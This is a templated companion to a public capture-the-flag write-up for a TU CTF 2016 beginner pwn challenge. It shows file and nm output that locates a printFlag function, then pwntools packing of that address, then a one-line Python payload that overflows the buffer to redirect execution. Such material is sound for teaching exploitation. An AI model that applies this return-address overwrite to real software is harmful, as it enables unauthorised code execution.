# bby's first elf (pwn 25)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F675426A5E9AA1F`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2016/pwn/bby-s-first-elf/kumar_abd/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2016/pwn/bby-s-first-elf/kumar_abd/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Tu CTF 2016
**Difficulty:** 

## Description

Public tu ctf 2016 write-up for bby's first elf (pwn 25).

## Concept

Reproduce the documented solution for bby's first elf (pwn 25) and recover the flag.

## Objective

Reproduce the documented solution for bby's first elf (pwn 25) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
hulkbuster@Jarvis:~/Downloads$ file 3d726802521a9ce2b24e2c3baf039915e48ad056 3d726802521a9ce2b24e2c3baf039915e48ad056: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=3fb9014d549efe4ce761146b736590eb9f7e281d, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
hulkbuster@Jarvis:~/Downloads$ nm 3d726802521a9ce2b24e2c3baf039915e48ad056
  0804a034 B __bss_start 0804a044 b completed.6591 0804a02c D __data_start 0804a02c W data_start 080484b0
  deregister_tm_clones 08048520 t __do_global_dtors_aux 08049f0c t __do_global_dtors_aux_fini_array_entry 0804a030
  __dso_handle 08049f14 d _DYNAMIC 0804a034 D _edata 0804a048 B _end U fclose@@GLIBC_2.1 U fflush@@GLIBC_2.0
  fgets@@GLIBC_2.0 08048684 T _fini U fopen@@GLIBC_2.1 08048698 R _fp_hw 08048540 t frame_dummy 08049f08 t
  __frame_dummy_init_array_entry 080487f4 r __FRAME_END__ 0804a000 d _GLOBAL_OFFSET_TABLE_ w __gmon_start__ 080483b4 T
  _init 08049f0c t __init_array_end 08049f08 t __init_array_start 0804869c R _IO_stdin_used U __isoc99_scanf@@GLIBC_2.7 w
  _ITM_deregisterTMCloneTable w _ITM_registerTMCloneTable 08049f10 d __JCR_END__ 08049f10 d __JCR_LIST__ w
  _Jv_RegisterClasses 08048680 T __libc_csu_fini 08048610 T __libc_csu_init U __libc_start_main@@GLIBC_2.0 080485c9 T main
  **0804856d T printFlag** U puts@@GLIBC_2.0 080484e0 t register_tm_clones 08048470 T _start 0804a040 B stdout@@GLIBC_2.0
  0804a034 D __TMC_END__ 080484a0 T __x86.get_pc_thunk.bx
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
hulkbuster@Jarvis:~/Downloads$ python Python 2.7.6 (default, Jun 22 2015, 17:58:13) [GCC 4.8.2] on linux2 Type "help", "copyright", "credits" or "license" for more information. >>> from pwn import * >>> p32(0x0804856d,endian="little") 'm\x85\x04\x08' >>>
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python -c 'print "m\x85\x04\x08"*40' | ./3d726802521a9ce2b24e2c3baf039915e48ad056.
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2016/pwn/bby-s-first-elf/kumar_abd/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2016/pwn/bby-s-first-elf/kumar_abd/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
